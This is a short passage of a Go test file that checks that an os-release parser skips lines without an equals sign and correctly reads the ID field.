		t.Fatalf("String() = %q, want the pretty name", got)
	}
}

func TestParseOSReleaseSkipsLinesWithoutEquals(t *testing.T) {
	t.Parallel()

	info, err := ParseOSRelease("this line has no equals sign\nID=fedora\n")
	if err != nil {
		t.Fatalf("ParseOSRelease() error: %v", err)
	}
	if info.ID != "fedora" {
		t.Fatalf("ParseOSRelease().ID = %q, want %q", info.ID, "fedora")
	}
}
